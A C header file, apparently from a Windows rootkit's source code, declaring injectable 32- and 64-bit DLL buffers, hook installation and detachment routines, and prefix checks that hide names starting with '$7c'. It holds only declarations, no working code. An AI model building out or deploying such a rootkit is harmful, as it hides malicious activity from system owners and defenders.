#include "ctmindef.h"
#ifndef _ROOTKIT_H
#define _ROOTKIT_H

/// <summary>
/// The 32-bit ct DLL.
/// </summary>
LPBYTE RootkitDll32;
/// <summary>
/// The size of the 32-bit ct DLL.
/// </summary>
DWORD RootkitDll32Size;
/// <summary>
/// The 64-bit ct DLL.
/// </summary>
LPBYTE RootkitDll64;
/// <summary>
/// The size of the 64-bit ct DLL.
/// </summary>
DWORD RootkitDll64Size;

/// <summary>
/// Initializes ct, writes the ct header and installs the hooks of the requested feature subset.
/// <para>This function returns FALSE, if ct is already injected, or if this process is either the ct service or a helper process, or the process starts with $7c.</para>
/// </summary>
/// <param name="featureMask">The hook subset to install (CT_FEATURE_*). 0 means CT_FEATURE_ALL.</param>
/// <returns>
/// TRUE, if ct was successfully loaded;
/// otherwise, FALSE.
/// </returns>
BOOL InitializeRootkit(DWORD featureMask);
/// <summary>
/// Detaches ct from this process.
/// </summary>
VOID UninitializeRootkit();
/// <summary>
/// A function that can be invoked using NtCreateThreadEx to detach ct from this process.
/// <para>The address of this function is written to the ct header.</para>
/// </summary>
static VOID DetachRootkit();

/// <summary>
/// Determines whether a string is hidden by prefix.
/// </summary>
/// <param name="str">The unicode string to be checked.</param>
/// <returns>
/// TRUE, if this string is hidden by prefix;
/// otherwise, FALSE.
/// </returns>
BOOL HasPrefix(LPCWSTR str);
/// <summary>
/// Determines whether a string is hidden by prefix.
/// </summary>
/// <param name="str">The unicode string to be checked.</param>
/// <returns>
/// TRUE, if this string is hidden by prefix;
/// otherwise, FALSE.
/// </returns>
BOOL HasPrefixU(UNICODE_STRING str);

#endif